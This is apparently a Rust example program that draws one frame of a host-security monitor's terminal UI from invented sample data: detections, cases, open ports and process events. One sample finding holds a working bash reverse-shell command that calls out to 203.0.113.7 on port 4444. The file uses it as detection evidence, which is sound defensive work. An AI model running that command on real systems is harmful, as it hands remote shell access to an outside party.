// SPDX-License-Identifier: Apache-2.0
//! One frame of the TUI in 24-bit colour with example data, to look at the
//! design: `cargo run -p vigil-cli --example tui_shot -- <1-9 0 - => [cols] [rows] [tr] [help|quiet]`
use ratatui::crossterm::event::KeyCode;
use serde_json::json;
use vigil_cli::glance::now;
use vigil_cli::tui::{app::App, theme::Theme, ui::dump_ansi};
use vigil_proto::ipc::*;
use vigil_proto::*;

fn rfc(unix: f64) -> String {
    // Good enough for an example: through the C library.
    let t = unix as libc::time_t;
    let mut tm: libc::tm = unsafe { std::mem::zeroed() };
    unsafe { libc::gmtime_r(&t, &mut tm) };
    format!("{:04}-{:02}-{:02}T{:02}:{:02}:{:02}.000Z", tm.tm_year + 1900, tm.tm_mon + 1, tm.tm_mday, tm.tm_hour, tm.tm_min, tm.tm_sec)
}

fn main() {
    let args: Vec<String> = std::env::args().skip(1).collect();
    let num = |i: usize, d: u16| args.get(i).and_then(|a| a.parse().ok()).unwrap_or(d);
    let has = |s: &str| args.iter().any(|a| a == s);
    let quiet = has("quiet");
    let mut a = App::new();
    a.theme = Theme::NIGHT;
    a.turkish = has("tr");
    for i in 0..60u32 {
        a.apply(FromCore::Status {
            status: StatusReport { options: Default::default(), held: 0,
                mode: if has("enforce") { Mode::Enforce } else { Mode::Shadow },
                ceiling: "remediate".into(),
                last_seq: 0,
                profile: "desktop".into(),
                processes: vec![
                    ProcStat { name: "vigil-core".into(), pid: 610, rss_kb: 9400, cpu_percent: 0.3 },
                    ProcStat { name: "vigil-sensor".into(), pid: 597, rss_kb: 11264, cpu_percent: 0.4 },
                    ProcStat { name: "vigil-responder".into(), pid: 600, rss_kb: 1536, cpu_percent: 0.0 },
                ],
                events_per_sec: 20.0 + 18.0 * (f64::from(i) / 4.0).sin().abs() as f32 + f64::from(i % 7) as f32,
                drops: 0,
                open_cases: 2,
                watched_files: 148,
                watch_overflow: vec![],
                drops_critical: 0,
                lag_ms: 3,
            },
        });
    }
    let n = now();
    let mut seq = 0;
    let mut dec = |a: &mut App, hours: f64, sev: &str, act: bool, case: u64, en: &str, tr: &str| {
        seq += 1;
        a.apply(FromCore::Decision {
            record: json!({"seq": seq, "time": rfc(n - hours * 3600.0), "kind": "decision", "case_id": case, "verdict": {"severity": sev},
                "arbiter": {"shadow": true, "approved": if act { json!([{"action": "x"}]) } else { json!([]) }}, "summary": {"en": en, "tr": tr}}),
        });
    };
    dec(&mut a, 26.0, "medium", false, 1, "A program without a port opened a raw socket. Reported only.", "Portu olmayan bir program ham soket açtı. Yalnızca bildirildi.");
    dec(&mut a, 19.0, "medium", false, 2, "npm read a token file. Reported only.", "npm bir anahtar dosyasını okudu. Yalnızca bildirildi.");
    dec(&mut a, 18.7, "medium", false, 2, "npm read a token file. Reported only.", "npm bir anahtar dosyasını okudu. Yalnızca bildirildi.");
    dec(&mut a, 13.2, "low", false, 3, "A UDP port was opened to the network by Zen. Reported only.", "Zen ağa açık bir UDP portu açtı. Yalnızca bildirildi.");
    if !quiet {
        dec(&mut a, 7.5, "high", true, 6, "A program ran from /tmp in a service. Vigil would have frozen it and denied the file.", "Bir serviste /tmp içinden program çalıştı. Vigil onu dondurur ve dosyayı engellerdi.");
        for h in [2.2, 2.1, 2.0, 1.9, 1.8] {
            dec(&mut a, h, "critical", true, 7, "A server process started a shell; the shell is connected to the network. Vigil would have frozen the process tree and killed it.", "Bir sunucu süreci kabuk başlattı; kabuk ağa bağlı. Vigil süreç ağacını dondurur ve sonlandırırdı.");
        }
    }
    a.apply(FromCore::Decision { record: json!({"seq": 90, "time": rfc(n - 1000.0), "kind": "mode_change", "summary": {"en": "Mode changed from enforce to shadow.", "tr": "Mod uygulamadan gölgeye geçti."}}) });
    if !quiet {
        a.apply(FromCore::Cases {
            cases: vec![
                CaseSummary { id: 7, severity: "critical".into(), rules: vec!["server_spawns_shell".into(), "reverse_shell_args".into()], actions: 2, updated: rfc(n - 6000.0) },
                CaseSummary { id: 6, severity: "high".into(), rules: vec!["exec_from_tmp_by_service".into()], actions: 1, updated: rfc(n - 27000.0) },
                CaseSummary { id: 3, severity: "low".into(), rules: vec!["unexpected_listener".into()], actions: 0, updated: rfc(n - 47000.0) },
            ],
        });
        a.apply(FromCore::Case {
            case: json!({"id": 7, "severity": "critical", "updated": rfc(n - 6000.0),
                "actions": [
                    {"id": "a-88-0", "status": "active", "action": Action::FreezeProcess { targets: vec![ProcessKey { pid: 4411, start_time_ns: 1 }, ProcessKey { pid: 4412, start_time_ns: 1 }], scripts: vec![] }},
                    {"id": "a-88-1", "status": "irreversible", "action": Action::KillProcessTree { targets: vec![ProcessKey { pid: 4412, start_time_ns: 1 }] }}],
                "findings": [
                    {"rule_id": "server_spawns_shell", "severity": "high", "subject": {"pid": 4411}, "evidence": {"image": "/usr/bin/bash", "parent": "/usr/sbin/nginx", "argv": "sh -c id"}},
                    {"rule_id": "reverse_shell_args", "severity": "critical", "subject": {"pid": 4412}, "evidence": {"image": "/usr/bin/bash", "argv": "bash -c exec 5<>/dev/tcp/203.0.113.7/4444; cat <&5 | while read line; do $line 2>&5 >&5; done", "cgroup": "/system.slice/nginx.service"}}]}),
        });
        a.apply(FromCore::Actions {
            actions: vec![
                ActionEntry { id: "a-88-0".into(), case: 7, action: Action::FreezeProcess { targets: vec![ProcessKey { pid: 4411, start_time_ns: 1 }], scripts: vec![] }, status: "active".into(), reversible: true },
                ActionEntry { id: "a-88-1".into(), case: 7, action: Action::KillProcessTree { targets: vec![ProcessKey { pid: 4412, start_time_ns: 1 }] }, status: "irreversible".into(), reversible: false },
            ],
        });
    }
    a.apply(FromCore::Exceptions {
        exceptions: vec![ExceptionEntry { subvol: 0, id: 1, rule: "portless_listener".into(), exe: "/usr/sbin/dhcpcd".into(), file: None, ctime: None, note: "lab dhcp".into(), added: rfc(n), by_uid: 0, hits: 17, last_hit: Some(rfc(n - 5000.0)) }],
    });
    let port = |proto, addr: &str, port, class: &str, exe: &str, pid, blocked| PortEntry { proto, addr: addr.parse().unwrap(), port, class: class.into(), exe: Some(exe.into()), pids: vec![pid], uid: 0, blocked };
    a.apply(FromCore::Ports {
        ports: vec![
            port(Proto::Tcp, "0.0.0.0", 22, "expected", "/usr/bin/sshd", 812, false),
            port(Proto::Tcp, "0.0.0.0", 6379, "forbidden", "/usr/bin/redis-server", 2211, true),
            port(Proto::Tcp, "127.0.0.1", 631, "local-only", "/usr/bin/cupsd", 900, false),
            port(Proto::Udp, "::", 5353, "expected", "/usr/bin/avahi-daemon", 701, false),
            port(Proto::Tcp, "0.0.0.0", 8000, "unexpected", "/usr/bin/python3.14", 5120, false),
        ],
    });
    let img = |p: &str| Image { path: p.into(), path_truncated: false, file: FileKey { dev: 1, ino: 1, generation: 0, ctime_sec: 0, ctime_nsec: 0, subvol: 0 }, flags: FileFlags::default() };
    let boot = vigil_boot();
    for i in 0..60u64 {
        let key = ProcessKey { pid: 4400 + i as u32, start_time_ns: 1 };
        let (comm, kind) = match i % 5 {
            0 => ("zsh", EventKind::Fork(ForkEvent { child: key, shares: false })),
            1 => ("git", EventKind::Exec(ExecEvent { filename: "git".into(), image: img("/usr/bin/git"), interpreter: None, argv: vec!["git".into(), "status".into(), "--short".into()], argv_truncated: false, parent: key, verdict: Verdict::Allowed, stdin: Default::default(), stdout: Default::default() })),
            2 => ("zen-bin", EventKind::Dns(DnsEvent { name: "example.org".into(), qtype: 1, server: "127.0.0.53".parse().unwrap(), port: 53 })),
            3 => ("npm", EventKind::FileAccess(FileAccessEvent { path: "/home/user/.npmrc".into(), class: "token".into(), write: false, op: Default::default(), file: img("x").file, denied: false })),
            _ => ("git", EventKind::Exit(ExitEvent { exit_code: 0 })),
        };
        a.apply(FromCore::Event {
            event: Event { schema: SCHEMA_VERSION.into(), seq: i, boot_ns: boot - (60 - i) * 700_000_000, process: ProcessRef { pid: key.pid, tid: key.pid, start_time_ns: 1, uid: 1000, gid: 1000, cgroup_id: 1, comm: comm.into() }, kind },
        });
    }
    a.on_key(KeyCode::Char(args.first().and_then(|s| s.chars().next()).unwrap_or('1')));
    if has("help") {
        a.on_key(KeyCode::Char('?'));
    }
    if has("pick") {
        a.on_key(KeyCode::Char('x'));
    }
    if has("panic") {
        a.on_key(KeyCode::Char('p'));
    }
    a.connected = !has("down");
    print!("{}", dump_ansi(&a, num(1, 130), num(2, 38)));
}

fn vigil_boot() -> u64 {
    let mut ts = libc::timespec { tv_sec: 0, tv_nsec: 0 };
    unsafe { libc::clock_gettime(libc::CLOCK_BOOTTIME, &mut ts) };
    ts.tv_sec as u64 * 1_000_000_000 + ts.tv_nsec as u64
}
